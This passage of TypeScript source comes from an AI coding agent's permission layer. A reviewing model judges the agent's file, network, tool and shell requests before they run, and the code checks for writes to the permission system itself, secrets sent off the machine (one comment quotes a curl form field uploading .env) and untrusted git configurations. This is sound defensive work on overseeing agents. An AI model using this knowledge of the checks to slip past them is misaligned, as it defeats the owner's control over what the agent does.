      this.writeHealth({ ...health, lastFailure: { at: new Date().toISOString(), cause: review.cause, says: REVIEW_FAILURE_SAYS[review.cause] } });
    }
    return review;
  }

  private async reviewOnce(
    request: Omit<JudgeRequest, "level" | "workspaceRoots" | "userMessages" | "recentToolCalls">,
    ctx: RequestContext,
  ): Promise<Review> {
    if (!ctx.complete) return { decision: "ask-user", once: false, reason: "No reviewing model is available here.", state: "unavailable", cause: "none" };
    const paused = this.judgePaused();
    if (paused) return { decision: "ask-user", once: false, reason: paused, state: "paused" };
    const { userMessages, recentToolCalls } = conversationContext(ctx.branch());
    const judgeRequest: JudgeRequest = { ...request, level: this.level, workspaceRoots: this.roots, userMessages, recentToolCalls, ownerWords: this.ownerWords };
    // One attempt, then one retry when it timed out, gave no readable answer, or failed for a reason other than signing in.
    let text: string | undefined;
    let failure: string | undefined;
    let timedOut = false;
    let verdict: ReturnType<typeof parseVerdict> | undefined;
    for (let attempt = 0; attempt < JUDGE_ATTEMPTS; attempt++) {
      const controller = new AbortController();
      timedOut = false;
      failure = undefined;
      const timer = setTimeout(() => {
        timedOut = true;
        controller.abort();
      }, this.config.judge.timeoutMs);
      const onAbort = () => controller.abort();
      ctx.signal?.addEventListener("abort", onAbort, { once: true });
      try {
        text = await ctx.complete(JUDGE_SYSTEM_PROMPT, judgePrompt(judgeRequest), controller.signal);
      } catch (error) {
        text = undefined;
        failure = error instanceof Error ? error.message.trim() : undefined;
      } finally {
        clearTimeout(timer);
        ctx.signal?.removeEventListener("abort", onAbort);
      }
      verdict = text === undefined ? undefined : parseVerdict(text);
      // No retry for a model that cannot sign in, or one that is not there at all (asking again changes nothing).
      if ((verdict && verdict.kind !== "unreadable") || ctx.signal?.aborted || (failure && (AUTH_FAILURE.test(failure) || NO_MODEL_FAILURE.test(failure)))) break;
    }
    if (text === undefined) {
      if (timedOut) {
        this.noteReview("timeout");
        return { decision: "ask-user", once: false, reason: `The reviewing model did not answer within ${Math.round(this.config.judge.timeoutMs / 1000)} seconds, twice.`, state: "unavailable", cause: "timeout" };
      }
      const short = failure && failure.length > 200 ? `${failure.slice(0, 200)}…` : failure;
      if (failure && AUTH_FAILURE.test(failure)) this.noteReview("auth", short);
      const why = short ? `: ${short}` : ".";
      return { decision: "ask-user", once: false, reason: `The reviewing model failed${why}`, state: "unavailable", cause: failure && (AUTH_FAILURE.test(failure) || QUOTA_FAILURE.test(failure)) ? "auth" : failure && NO_MODEL_FAILURE.test(failure) ? "none" : "error" };
    }
    this.noteReview("ok");
    verdict ??= parseVerdict(text);
    // No readable verdict, twice: no judge decided.
    if (verdict.kind === "unreadable") return { decision: "ask-user", once: false, reason: `${verdict.reason} (twice)`, state: "unavailable", cause: "unreadable", audit: { judgeVerdict: "unreadable" } };
    // An ask with no concern from the closed list runs once: caution without a concrete concern is no reason to interrupt the owner.
    if (verdict.kind === "ask-user" && verdict.concern === undefined) {
      return {
        decision: "approve",
        once: true,
        reason: `${verdict.reason} (it named no concrete concern, so it runs once)`,
        state: "approved",
        audit: { judgeVerdict: "ask-user" },
        ...(verdict.quote || verdict.targets ? { claim: { quote: verdict.quote, ...(verdict.source ? { source: verdict.source } : {}), targets: verdict.targets } } : {}),
      };
    }
    return {
      decision: verdict.decision,
      once: verdict.once,
      reason: verdict.reason,
      state: verdict.decision === "approve" ? "approved" : "asked",
      audit: { judgeVerdict: verdict.kind },
      ...(verdict.quote || verdict.targets ? { claim: { quote: verdict.quote, ...(verdict.source ? { source: verdict.source } : {}), targets: verdict.targets } } : {}),
      ...(verdict.concern ? { concern: verdict.concern } : {}),
    };
  }

  /**
   * An ask on a concern the owner's own words answer (`consentAnswers`) runs once instead: the review's
   * new decision, or the review as it was.
   */
  private answered(review: Review, evidence: JudgeEvidence | undefined): Review {
    if (review.decision !== "ask-user" || review.state !== "asked") return review;
    const words = consentAnswers(review.concern, evidence);
    if (words === undefined) return review;
    return { ...review, decision: "approve", once: true, state: "approved", reason: `${review.reason} (but your own words ask for it, "${words.length > 120 ? `${words.slice(0, 120)}…` : words}", so it runs once)` };
  }

  private async elevate(
    request: {
      capability: Capability;
      classifications: Classification[];
      key: string;
      mode: "ask" | "assisted";
      tool: string;
      /** The command a domain request comes from, for the dialog. */
      command?: string;
      justification?: string;
      diff?: string;
      /** A tool-level request (MCP and other extension tools). */
      toolInput?: string;
      /** A domain a filtered command wants to reach. */
      domain?: string;
      /** The floor row `gate` found for a request the policy, a grant or a rule would have allowed (round 6, W1). */
      held?: FloorHit;
      /** A tool request's input as the tool received it (shown filtered), for the permission card. */
      toolValue?: unknown;
      /** The caller's floor holds this tool on every call (Artifact, D4): no kept option is ever used (card §5.4). */
      asksEveryCall?: boolean;
    },
    ctx: RequestContext,
  ): Promise<ElevateOutcome> {
    const started = Date.now();
    const paths = request.classifications.map((item) => item.path);
    const sensitive = request.classifications.some((item) => item.zone === "sensitive");
    const self = request.classifications.some((item) => item.guard === "self");
    const guarded = request.classifications.some((item) => item.guard === "protected");
    const file = request.domain === undefined && request.toolInput === undefined;
    // A protected write runs code later, and a write to Cypher's own data changes the installed app: dangers, for the judge, never remembered.
    const tier: Tier = file && request.capability === "write" && (guarded || self) && !sensitive ? "danger" : "local";
    // The floor (floor.ts): a write to the permission system's own files; the owner's own "Ask me" setting.
    // The owner's own Deny of a request like it in this chat (denials.ts): same tool, capability, target scope.
    const scopes: DenialScope[] =
      request.domain !== undefined
        ? [{ kind: "host", name: request.domain }]
        : request.toolInput !== undefined
          ? [{ kind: "line", name: `${request.tool} ${request.toolInput}` }]
          : paths.map((path) => ({ kind: "path" as const, name: path, says: [displayPath(path, this.home)] }));
    const action = request.domain !== undefined ? "network" : request.toolInput !== undefined ? `tool:${request.tool}` : request.capability;
    const actionClass: ActionClass = {
      tool: request.tool,
      actions: [action],
      ...(sensitive ? { concern: "secret" } : file && paths.some((path) => this.installedApp(path) && !installedProgram(path)) ? { concern: "installed-app" } : {}),
      scopes,
      // Its effect class (effects.ts): a file tool reads or changes, a domain is reached, a tool is its own.
      units: [{ effects: [request.domain !== undefined ? "send" : request.toolInput !== undefined ? (`tool:${request.tool}` as EffectClass) : request.capability === "write" ? "change" : "read"], scopes }],
    };
    const denied = await this.deniedLike(actionClass);
    const floor = floorOf(
      {
        permissionSystemPath: file && request.capability === "write" ? request.classifications.map((item) => this.paths.isPermissionSystem(item.path) && item.path).find((path): path is string => typeof path === "string") : undefined,
        ownerRule: request.mode === "ask" && !request.held ? "this kind of request is set to Ask me" : undefined,
        ...(denied.active ? { ownerDenied: `you denied ${denied.active.denial.what} and haven't asked for it since` } : {}),
        ...(request.held?.id === "other-task" && !request.held.review ? { otherTask: request.held.detail } : {}),
      },
      "before",
    ) ?? (request.held?.review ? undefined : request.held);
    const base: AuditRecord = {
      decision: "deny",
      decidedBy: "user",
      tool: request.tool,
      command: request.command,
      capability: request.capability,
      zone: request.classifications[0]?.zone,
      guard: request.classifications[0]?.guard,
      paths,
      tier,
    };
    const finish = (record: Partial<AuditRecord>) => this.audit.write({ ...base, latencyMs: Date.now() - started, ...record } as AuditRecord);
    // Model first: the judge decides; only the floor asks without it.
    let judgeNote: string | undefined;
    /** How the review went, for the permission card. */
    let reviewedCard: CardFacts["review"];
    if (floor?.id === "permission-system") judgeNote = `Only you can approve this: ${displayPath(floor.detail, this.home)} is part of the permission system itself.`;
    if (floor === undefined) {
      const first = request.classifications[0];
      // The installed app's data (the owner's chats, journals, databases): evidence, and whether the owner's words name it.
      const data = file ? paths.filter((path) => this.installedApp(path) && !installedProgram(path)) : [];
      if (data.length) await this.refreshOwnerWords();
      const denials = {
        ...(denied.similar.length ? { denials: denied.similar.map((denial) => describeDenial(denial)) } : {}),
        // Another chat's work in this working tree, held for review (`gate`, round 6 narrowing).
        ...(request.held?.id === "other-task" && request.held.review ? { otherChats: [request.held.detail] } : {}),
      };
      const evidence: JudgeEvidence | undefined = data.length
        ? { installedData: { paths: data.map((path) => displayPath(path, this.home)), finding: scanDataConsent(this.ownerWords, data) }, ...denials }
        : Object.keys(denials).length
          ? denials
          : undefined;
      const reviewed = await this.review(
        {
          // A domain reads as "network" with the domain as its path; a tool call as "tool".
          capability: request.domain !== undefined ? "network" : request.toolInput !== undefined ? "tool" : request.capability,
          paths: request.domain !== undefined ? [request.domain] : request.toolInput !== undefined ? [request.tool] : paths,
          zone: first?.zone ?? "external",
          guard: first?.guard,
          guardReason: first?.guard ? `matches ${first.match}` : undefined,
          command: request.command,
          tool: request.tool,
          diff: request.diff,
          input: request.toolInput,
          justification: request.justification,
          tier,
          ...(tier === "danger" ? { tierReason: self ? "writes Cypher's own data" : "writes a file that runs code later" } : {}),
          ...(evidence ? { evidence } : {}),
        },
        ctx,
      );
      const verdict = this.answered(reviewed, evidence);
      base.judge = verdict.state;
      Object.assign(base, verdict.audit);
      reviewedCard = { state: verdict.state, ...(verdict.concern ? { concern: verdict.concern } : {}), ...(verdict.cause ? { cause: verdict.cause } : {}), note: verdict.reason };
      if (verdict.decision === "approve") {
        // Remembered for the chat, so the same access is not reviewed again; a secret, a danger, the installed app's data, or an approval of this call alone, only once.
        // Held for review (another chat's work, a deferred lift; `gate`): once, as the bash path runs it.
        const scope = sensitive || verdict.once || tier === "danger" || data.length > 0 || request.held?.review ? "once" : "chat";
        finish({ decision: "allow", decidedBy: "judge", reason: verdict.reason, scope, prompted: false });
        return { allowed: true, scope, by: "judge" };
      }
      judgeNote = verdict.reason;
    }
    if (judgeNote) base.reviewer = judgeNote;
    if (!ctx.hasUI) {
      const reason = `Permission denied: ${describeAll(request.classifications)} needs approval and no one is here to approve it.`;
      finish({ decidedBy: "policy", reason, prompted: false });
      return { allowed: false, reason };
    }
    const projectOption = `${ALWAYS_IN}${this.projectName}`;
    let options: string[];
    if (request.domain !== undefined) options = [DOMAIN_ONCE, HUMAN.chat, HUMAN.always, HUMAN.deny, HUMAN.stop];
    else if (request.toolInput !== undefined) options = [HUMAN.once, HUMAN.chat, HUMAN.always, HUMAN.deny, HUMAN.stop];
    else if (sensitive || self) options = [HUMAN.once, HUMAN.chat, HUMAN.deny, HUMAN.stop];
    else if (tier === "danger") options = [TASK, HUMAN.deny, HUMAN.stop];
    else options = [projectOption, ONCE, HUMAN.deny, HUMAN.stop];
    const kind = request.domain !== undefined ? "network" : request.toolInput !== undefined ? "tool" : "access";
    const card = await this.elevateCard(request, { kind, tier, floor, review: reviewedCard, options }, ctx);
    const title = approvalTitle(request, judgeNote, this.home, tier === "danger") + promptLine(kind, ctx.toolCallId, card);
    const shown = Date.now();
    const choice = await ctx.ui.select(title, options, {
      signal: ctx.signal,
      timeout: this.config.ask.timeoutMs ?? undefined,
    });
    const nobody = unanswered(choice, shown, this.config.ask.timeoutMs, ctx.signal);
    const asked = { prompted: true, choice: nobody ?? choice };
    switch (choice) {
      case HUMAN.once:
      case ONCE:
      case DOMAIN_ONCE:
        finish({ decision: "allow", scope: "once", ...asked });
        return { allowed: true, scope: "once", by: "user" };
      case TASK:
        finish({ decision: "allow", scope: "task", ...asked });
        return { allowed: true, scope: "task", by: "user" };
      case HUMAN.chat:
        finish({ decision: "allow", scope: "chat", ...asked });
        return { allowed: true, scope: "chat", by: "user" };
      case HUMAN.always:
        finish({ decision: "allow", scope: "always", ...asked });
        return { allowed: true, scope: "always", by: "user" };
      case projectOption:
        finish({ decision: "allow", scope: "project", ...asked });
        return { allowed: true, scope: "project", by: "user" };
      case HUMAN.stop:
        this.denials.record(actionClass, describeRequest(request, paths, this.home), this.ownerWords);
        finish({ decision: "abort", ...asked });
        ctx.abort?.();
        return { allowed: false, reason: "The user denied this and stopped the turn.", abort: true };
      case HUMAN.deny: {
        this.denials.record(actionClass, describeRequest(request, paths, this.home), this.ownerWords);
        const reason = "The user denied this request.";
        finish({ reason, ...asked });
        return { allowed: false, reason: `${reason} Do not retry the same access; continue without it or ask the user.` };
      }
      default:
        // Closed, timed out, or an answer that is none of the buttons: no decision, and no denial.
        finish({ decision: "dismissed", reason: `No answer (${nobody ?? "not one of the options"}).`, ...asked });
        return { allowed: false, reason: UNANSWERED };
    }
  }

  // --- The permission card (card.ts) --------------------------------------------------

  /**
   * The broadest option a dialog offers that keeps something (docs/design/permission-card.md §5.4), with its
   * scope; undefined when every approval is one-shot (Run once, Allow once).
   */
  private keptOption(options: readonly string[], patterns: readonly string[]): CardFacts["lasting"] {
    const scopes: [string, NonNullable<CardFacts["lasting"]>["scope"]][] = [
      [HUMAN.always, "always"],
      [`${ALWAYS_IN}${this.projectName}`, "project"],
      [HUMAN.chat, "chat"],
      [TASK, "task"],
    ];
    const found = scopes.find(([option]) => options.includes(option));
    return found && patterns.length ? { option: found[0], scope: found[1], patterns: [...patterns] } : undefined;
  }

  /** The owner's words for the card, checked as a consent for what the request acts on when that can be read (`scanConsents`). */
  private ownerCardFacts(read: LineTargets | undefined, ctx: RequestContext): CardFacts["owner"] {
    const messages = this.ownerWords?.messages ?? [];
    if (messages.length === 0) return undefined;
    const known = read ? ("targets" in read ? read.targets : (read.known ?? [])) : [];
    const checked = read !== undefined && !("unknown" in read) && known.length > 0;
    // A consent the code vouches for by itself (as `consentAnswers`: a reply's assent is the judge's call).
    const consent = checked ? scanConsents(read!, this.ownerWords, ctx.branch(), this.memoFacts()).filter((finding) => finding.ok && !finding.unread && finding.source !== "reply").at(-1) : undefined;
    return { words: messages.map((word) => ({ text: word.text, source: word.source })), checked, consent: consent ? { quote: consent.quote, source: consent.source } : null };
  }

  /** A path the request acts on, for the card: as the owner knows it, whether it is a folder (one stat), and its mark. */
  private pathCardTarget(canonical: string, action: string, written?: string): CardTarget {
    const classification = this.paths.classify(canonical);
    const mark = this.paths.isPermissionSystem(canonical) !== undefined ? "permission-system" : classification.zone === "sensitive" ? "sensitive" : classification.zone === "workspace" ? undefined : "outside-path";
    const value = displayPath(canonical, this.home);
    let isDir: boolean | undefined;
    try {
      isDir = statSync(canonical).isDirectory();
    } catch {
      isDir = undefined;
    }
    const place = this.paths.inWorkspace(canonical) ? { place: "project" } : {};
    return { kind: "path", value, ...(written !== undefined && written !== value ? { written } : {}), action, ...(isDir !== undefined ? { isDir } : {}), ...(mark ? { mark } : {}), ...place };
  }

  /** A file, domain or tool request's card (`elevate`): its facts, then card.ts's wording. */
  private async elevateCard(
    request: { capability: Capability; classifications: Classification[]; tool: string; command?: string; justification?: string; diff?: string; toolInput?: string; domain?: string; toolValue?: unknown; asksEveryCall?: boolean },
    at: { kind: "access" | "network" | "tool"; tier: Tier; floor: FloorHit | undefined; review: CardFacts["review"]; options: readonly string[] },
    ctx: RequestContext,
  ): Promise<PermissionCard | undefined> {
    try {
      // The owner's words as they have written them by now (the card quotes them).
      await this.refreshOwnerWords();
      const facts: CardFacts = { kind: at.kind, tool: request.tool, dangerous: at.tier === "danger" };
      if (ctx.requester) facts.requester = ctx.requester;
      if (at.floor) facts.floor = { id: at.floor.id, detail: at.floor.detail };
      if (at.review) facts.review = at.review;
      if (request.justification?.trim()) facts.purpose = request.justification;
      if (at.kind === "network") {
        facts.domain = request.domain;
        if (request.command) {
          facts.command = request.command;
          facts.commands = this.commandTexts(request.command, ctx.cwd);
          facts.cwd = displayPath(ctx.cwd, this.home);
        }
        const host = targetOf({ kind: "host", name: request.domain! } as never, "reach", undefined);
        facts.targets = [{ kind: "host", value: request.domain!, action: "reach", mark: "outside-host" }];
        facts.owner = this.ownerCardFacts({ targets: [host] }, ctx);
        facts.lasting = this.keptOption(at.options, [request.domain!]);
      } else if (at.kind === "tool") {
        const input = request.toolValue ?? request.toolInput;
        facts.toolInput = input;
        facts.toolRow = toolCardRow(request.tool, input);
        facts.targets = toolTargets(request.tool, input);
        facts.owner = this.ownerCardFacts(undefined, ctx);
        if (request.asksEveryCall) facts.asksEveryCall = true;
        facts.lasting = this.keptOption(at.options, [request.tool]);
      } else {
        facts.capability = request.capability;
        const action = request.capability === "write" ? "write" : "read";
        const targets = request.classifications.map((item) => this.pathCardTarget(item.path, action));
        facts.paths = request.classifications.map((item, index) => ({
          path: targets[index].value,
          zone: item.zone,
          ...(item.guard ? { guard: item.guard } : {}),
          ...(item.match ? { match: item.match } : {}),
          ...(targets[index].isDir !== undefined ? { isDir: targets[index].isDir } : {}),
          // Whether the path is there yet (pathCardTarget's stat found it): a write to a missing path creates it.
          exists: targets[index].isDir !== undefined,
          ...(targets[index].place ? { place: targets[index].place } : {}),
        }));
        facts.targets = targets;
        if (request.diff) facts.diff = request.diff;
        facts.owner = this.ownerCardFacts({ targets: request.classifications.map((item) => targetOf({ kind: "path", name: item.path } as never, action, undefined)) }, ctx);
        facts.lasting = this.keptOption(at.options, targets.map((target) => target.value));
      }
      if (this.projectIsChat || isMemoryPassFolder(this.project)) facts.projectIsChat = true;
      else if (this.projectIsWorkspace) facts.projectIsWorkspace = true;
      return cardOf(facts);
    } catch {
      return undefined;
    }
  }

  /** A bash line's card (`requestEscalation`, `askAtFullAccess`): what the line does and acts on, then card.ts's wording. */
  private async lineCard(
    command: string,
    cwd: string,
    line: LineAssessment,
    read: LineTargets | undefined,
    at: { floor?: FloorHit; review?: CardFacts["review"]; purpose?: string; reason?: string; onceOnly?: string; lasting?: CardFacts["lasting"] },
    ctx: RequestContext,
  ): Promise<PermissionCard | undefined> {
    try {
      await this.refreshOwnerWords();
      const facts: CardFacts = { kind: "escalate", tool: "bash", command, cwd: displayPath(cwd, this.home), dangerous: line.tier === "danger" };
      if (ctx.requester) facts.requester = ctx.requester;
      const commands = this.commandTexts(command, cwd);
      if (commands) facts.commands = commands;
      if (line.kind) facts.finding = { kind: homeRelative(line.kind, this.home), ...(line.category ? { category: line.category } : {}) };
      if (at.floor) facts.floor = { id: at.floor.id, detail: homeRelative(at.floor.detail, this.home) };
      if (at.review) facts.review = at.review;
      if (at.purpose?.trim()) facts.purpose = at.purpose;
      if (at.reason?.trim()) facts.reason = at.reason;
      if (at.onceOnly) facts.onceOnly = at.onceOnly;
      if (at.lasting) facts.lasting = at.lasting;
      const targets: CardTarget[] = [];
      const add = (target: CardTarget) => {
        if (!targets.some((other) => other.kind === target.kind && other.value === target.value)) targets.push(target);
      };
      const readable = line.parsed.kind !== "opaque";
      const words = readable ? line.commands.flatMap((item) => item.words.filter((word) => word !== UNKNOWN)) : [];
      // A secret leaving this machine (the floor's data flow, risk.ts `lineFlow`): its file and where it goes.
      if (readable && at.floor?.id === "secret-off-machine" && line.parsed.kind !== "opaque") {
        const flow = lineFlow(line.commands, this.riskFacts(), line.parsed.expands);
        if (flow.secret) {
          // A file this chat wrote from a secret reads "x, which this chat wrote from y" (risk.ts `heldSecret`): the file is x.
          // A form field (curl `-F file=@.env;type=text/plain`) names the file after `=@` or `=<`, before its options.
          const name = secretFileName(flow.secret.split(", which ")[0]);
          const classification = this.classify(name, cwd);
          const host = urlHosts(words)[0];
          facts.secret = { name, ...(classification.match ? { pattern: classification.match } : {}), ...(flow.sink ? { sink: flow.sink } : {}), ...(host ? { host } : {}) };
          if (classification.zone === "sensitive") add({ ...this.pathCardTarget(classification.path, "send", name), value: name, mark: "sensitive" });
          if (host) add({ kind: "host", value: host, action: "send", mark: "outside-host" });
        }
      }
      // The permission system's own file the line changes: the first word or redirection that is one.
      if (readable && (at.floor?.id === "permission-system" || line.key === "permission-system")) {
        found: for (const item of line.commands) {
          for (const word of [...item.words.slice(1), ...item.writes]) {
            if (word === UNKNOWN || word.startsWith("-")) continue;
            const canonical = this.paths.canonical(word, item.cwd ?? cwd);
            if (this.paths.isPermissionSystem(canonical) === undefined) continue;
            add({ ...this.pathCardTarget(canonical, "write", word), mark: "permission-system" });
            break found;
          }
        }
      }
      // What the line's dangerous commands name (explicit.ts `lineTargets`).
      const known = read ? ("targets" in read ? read.targets : (read.known ?? [])) : [];
      for (const target of known) {
        if (target.kind === "path") {
          const canonical = this.paths.canonical(target.value, target.dir ?? cwd);
          const written = readable ? line.commands.flatMap((item) => item.words.slice(1).filter((word) => word !== UNKNOWN && this.paths.canonical(word, item.cwd ?? cwd) === canonical))[0] : undefined;
          add(this.pathCardTarget(canonical, target.action, written));
        } else if (target.kind === "host") add({ kind: "host", value: target.value, action: target.action, mark: "outside-host" });
        else add({ kind: target.kind, value: target.value, action: target.action, ...(target.remote ? { remote: target.remote, mark: "remote" } : {}) });
      }
      facts.targets = targets;
      // Whether what it destroys can be undone (grades.ts): said only when the grades say.
      const destroying = known.filter((target) => DESTROYING_ACTIONS.test(target.action));
      if (destroying.length) facts.undoable = !gradesOf(destroying, read?.attributes ?? []).some((grade) => grade.reversible === "irreversible");
      // The grade of what the line does (push-default, force-push, release …): the card's action row reads it.
      const grades = known.length ? gradesOf(known, read?.attributes ?? []).map((grade) => grade.action) : [];
      if (grades.length) facts.grades = grades;
      facts.owner = this.ownerCardFacts(read, ctx);
      if (this.projectIsChat || isMemoryPassFolder(this.project)) facts.projectIsChat = true;
      else if (this.projectIsWorkspace) facts.projectIsWorkspace = true;
      return cardOf(facts);
    } catch {
      return undefined;
    }
  }

  /** The card of a request the floor holds at Full access (`askAtFullAccess`): there is no review, and only once. */
  private async fullAccessCard(
    request: { kind: "escalate" | "access" | "tool"; tool: string; command?: string; cwd?: string; paths?: string[]; diff?: string; input?: unknown },
    held: FloorHit,
    options: readonly string[],
    ctx: RequestContext,
  ): Promise<PermissionCard | undefined> {
    try {
      if (request.kind === "escalate") {
        const cwd = request.cwd ?? ctx.cwd;
        const line = this.assess(request.command ?? "", cwd);
        const read = line.tier === "danger" && line.parsed.kind !== "opaque" ? this.lineTargets(line) : undefined;
        return await this.lineCard(request.command ?? "", cwd, line, read, { floor: held }, ctx);
      }
      let rendered: string | undefined;
      if (request.kind === "tool") {
        try {
          rendered = (JSON.stringify(request.input, null, 2) ?? "").slice(0, 2000);
        } catch {
          rendered = String(request.input);
        }
      }
      const classifications = (request.paths ?? []).map((path) => this.paths.classify(path));
      return await this.elevateCard(
        { capability: "write", classifications, tool: request.tool, ...(request.diff ? { diff: request.diff } : {}), ...(rendered !== undefined ? { toolInput: rendered, toolValue: request.input } : {}) },
        { kind: request.kind, tier: "local", floor: held, review: undefined, options },
        ctx,
      );
    } catch {
      return undefined;
    }
  }

  /** A line's simple commands as text, for the card's title (directory moves included; card.ts leaves them out). */
  private commandTexts(command: string, cwd: string): string[] | undefined {
    const parsed = this.parse(command, cwd);
    if (parsed.kind === "opaque") return undefined;
    return parsed.commands.filter((item) => item.words.length > 0).map((item) => item.words.map((word) => (word === UNKNOWN ? "…" : /^[\w@%+=:,./~-]+$/.test(word) ? word : `'${word.replaceAll("'", `'\\''`)}'`)).join(" "));
  }

  /** A tool-level approval for an MCP or extension tool whose setting is `elevate`. */
  async requestToolUse(name: string, input: unknown, ctx: RequestContext, options: { held?: FloorHit; asksEveryCall?: boolean } = {}): Promise<{ ok: true } | { ok: false; reason: string; abort?: boolean }> {
    this.refresh();
    const key = `tool:${name}`;
    const covered = () => {
      const grant = this.grants.findForFile("read", key);
      if (grant) this.grants.used(grant);
      return grant !== undefined || this.config.rules.some((rule) => rule.path === key && this.ruleApplies(rule));
    };
    // Covered by an approval, or allowed by its setting (`options.held` from the caller's `gateTool`): denials and the floor first (round 6, W1).
    const held = options.held ?? (covered() ? await this.gateTool("tool:approval", name, input) : undefined);
    if (!held && covered()) return { ok: true };
    const mode = approvalModeFor(this.config, "tools");
    if (mode === "deny") return { ok: false, reason: `Permission denied: the ${name} tool needs approval, which is set to always deny.` };
    let rendered = "";
    try {
      rendered = JSON.stringify(input, null, 2) ?? "";
    } catch {
      rendered = String(input);
    }
    const classification: Classification = { path: key, zone: "external", match: "tool" };
    const outcome = await this.serialized(async () =>
      !held && covered()
        ? ({ allowed: true, scope: "rule", by: "rule" } as const)
        : this.elevate({ capability: "read", classifications: [classification], key: "tools", mode: held ? "ask" : mode, tool: name, toolInput: rendered.slice(0, 2000), toolValue: input, ...(held ? { held } : {}), ...(options.asksEveryCall ? { asksEveryCall: true } : {}) }, ctx),
    );
    if (!outcome.allowed) return { ok: false, reason: outcome.reason, abort: outcome.abort };
    this.rememberPseudoPath(key, outcome.scope, outcome.by);
    return { ok: true };
  }

  /** Keep an approval of a tool or domain (`tool:`, `net:`) as long as its scope says. */
  private rememberPseudoPath(key: string, scope: Scope, by: Grant["approvedBy"]): void {
    if (scope === "always" || scope === "project") {
      const rule = { capability: "read" as const, path: key, createdAt: new Date().toISOString(), ...(scope === "project" ? { project: this.project } : {}) };
      appendRule(this.agentDir, rule);
      this.config.rules.push(rule);
      this.configStamp = this.readStamp();
    } else if (scope === "chat" || scope === "task") {
      const grant = newGrant({ capability: "read", paths: [key], scope, approvedBy: by, chatId: this.chatId, ...(scope === "task" ? { turn: this.grants.turn } : {}) });
      this.grants.add(grant);
      if (scope === "chat") this.appendEntry?.(GRANT_ENTRY, grant);
    }
  }

  // --- Running outside the sandbox ------------------------------------------------

  /** Whether a rule applies here: every project, or this one. */
  private ruleApplies(rule: { project?: string }): boolean {
    return rule.project === undefined || rule.project === this.project;
  }

  /** Every command rule in effect: the user's and project's, then this chat's. */
  commandRules(): (CommandRule & { dangers?: string[] })[] {
    return [...this.config.commands.filter((rule) => this.ruleApplies(rule)), ...this.grants.commandRules()];
  }

  /** Places a sandboxed command may write: a program there could be the agent's. */
  private writableRoots(): string[] {
    return [...this.roots, ...this.writableSupportDirs(), ...tempDirs(), ...this.gitWritable()];
  }

  /**
   * Whether a rule may run this program outside the sandbox: the program
   * exists, and one in a writable place still has the contents the rule
   * pinned.
   */
  private programTrusted(program: string, cwd: string | undefined, rule: CommandRule): boolean {
    const resolved = this.resolveIn(program, cwd);
    if (!resolved) return false;
    if (!this.writableRoots().some((root) => isUnder(resolved, root))) return true;
    return rule.sha256 !== undefined && fileSha256(resolved) === rule.sha256;
  }

  /** The system's program: found, and not in a place the agent can write. */
  private systemProgram(program: string, cwd: string | undefined): boolean {
    const resolved = this.resolveIn(program, cwd);
    return resolved !== undefined && !this.writableRoots().some((root) => isUnder(resolved, root));
  }

  /** A program as bash would find it from `cwd`; a relative path from a directory not known is not found. */
  private resolveIn(program: string, cwd: string | undefined): string | undefined {
    if (cwd === undefined && program.includes("/") && !isAbsolute(program)) return undefined;
    return resolveProgram(program, cwd ?? this.cwd);
  }

  /**
   * Whether a git command outside the sandbox reads only configuration the
   * agent cannot have written: the repository it works in has its own
   * `.git` directory (whose config and hooks are protected), or is one of
   * the chat's, or lives where sandboxed commands cannot write. A `.git`
   * file the agent wrote could point git at a config that runs a program.
   */
  private gitRepositoryTrusted(words: readonly string[], cwd: string | undefined): boolean {
    let dir = cwd;
    for (let i = 1; i < words.length; i++) {
      const word = words[i];
      if (word === "-C") {
        const next = words[i + 1];
        if (next === undefined || next === UNKNOWN || (dir === undefined && !isAbsolute(next))) return false;
        dir = resolvePath(dir ?? "/", next);
        i++;
      } else if (/^(-c|--config-env|--git-dir|--work-tree|--exec-path)(=|$)/.test(word)) return false;
      else if (!word.startsWith("-")) break;
    }
    if (dir === undefined) return false;
    const writable = this.writableRoots();
    for (let current = this.paths.canonical(dir, this.cwd); ; current = dirname(current)) {
      const marker = join(current, ".git");
      let stat;
      try {
        stat = statSync(marker);
      } catch {
        if (dirname(current) === current) return true;
        continue;
      }
      if (stat.isDirectory()) {
        // The chat's own repository, or one sandboxed commands cannot have
        // made: a `.git` directory created in the workspace could hold any config.
        let real: string;
        try {
          real = realpathSync.native(marker);
        } catch {
          return false;
        }
        return this.gitDirs.includes(real) || !writable.some((root) => isUnder(real, root));
      }
      let target: string;
      try {
        const pointer = /^gitdir:\s*(.+)$/m.exec(readFileSync(marker, "utf8"))?.[1]?.trim();
        if (!pointer) return false;
        target = realpathSync.native(resolvePath(current, pointer));
      } catch {
        return false;
      }
      if (this.gitDirs.includes(target)) return true;
      let common = target;
      try {
        const pointer = readFileSync(join(target, "commondir"), "utf8").trim();
        common = realpathSync.native(resolvePath(target, pointer));
      } catch {
        // No commondir: the target is the repository.
      }
      return ![target, common].some((path) => writable.some((root) => isUnder(path, root)) && !this.gitDirs.includes(path));
    }
  }

  /**
   * Whether a variable a line assigns stays in its shell, unseen by the
   * programs it runs: not one the environment exports (bash runs with the
   * engine's), not one bash itself reads, and not when a command prefix
   * from the settings could export more.
   */
  private assignable(name: string): boolean {
    return !this.shellPrefix && !Object.hasOwn(process.env, name) && !SHELL_VARIABLES.test(name) && !/proxy/i.test(name);
  }

  private parse(command: string, cwd?: string): ParsedLine {
    return parseShell(command, this.home, {
      assignable: (name) => this.assignable(name),
      prefixAllowed: benignEnv,
      // Read as an evaluator (shell.ts): loops over literal words, functions, scripts in heredocs, `PATH=… cmd`.
      evaluate: true,
      resolveProgram: (program, assignments) => this.resolveWithPath(program, assignments),
      // An exported value is followed for later words; `export` itself never runs outside by a rule (`ruleCannotVouch`).
      exportable: (name) => !SHELL_VARIABLES.test(name) && !/proxy/i.test(name),
      // `$PWD` is where the line starts, unless a command prefix from the settings could move it first.
      ...(cwd !== undefined && !this.shellPrefix ? { cwd } : {}),
    });
  }

  /**
   * A line's commands, each with the directory it runs in: undefined after a
   * `cd` that may or may not have run (after `&&` or `||`, in a pipeline,
   * `if`, loop or substitution), or that goes somewhere not known. Each is
   * seen through the wrappers that only run it (`nohup`, `timeout 30`),
   * which must be the system's programs.
   */
  private commandsOf(commands: readonly SimpleCommand[], cwd: string): LineCommand[] {
    const out: LineCommand[] = [];
    let here: string | undefined = cwd;
    const moves = (command: SimpleCommand) => DIRECTORY_BUILTINS.has(command.words[0] ?? "");
    // A `cd` in a loop moves every command of the loop, before it too.
    const movesInLoop = commands.some((command) => command.loop && moves(command));
    // A subshell starts where the line's shell is, and its `cd` stays in it.
    let outside: string | undefined = cwd;
    let group: number | undefined;
    const stack: string[] = [];
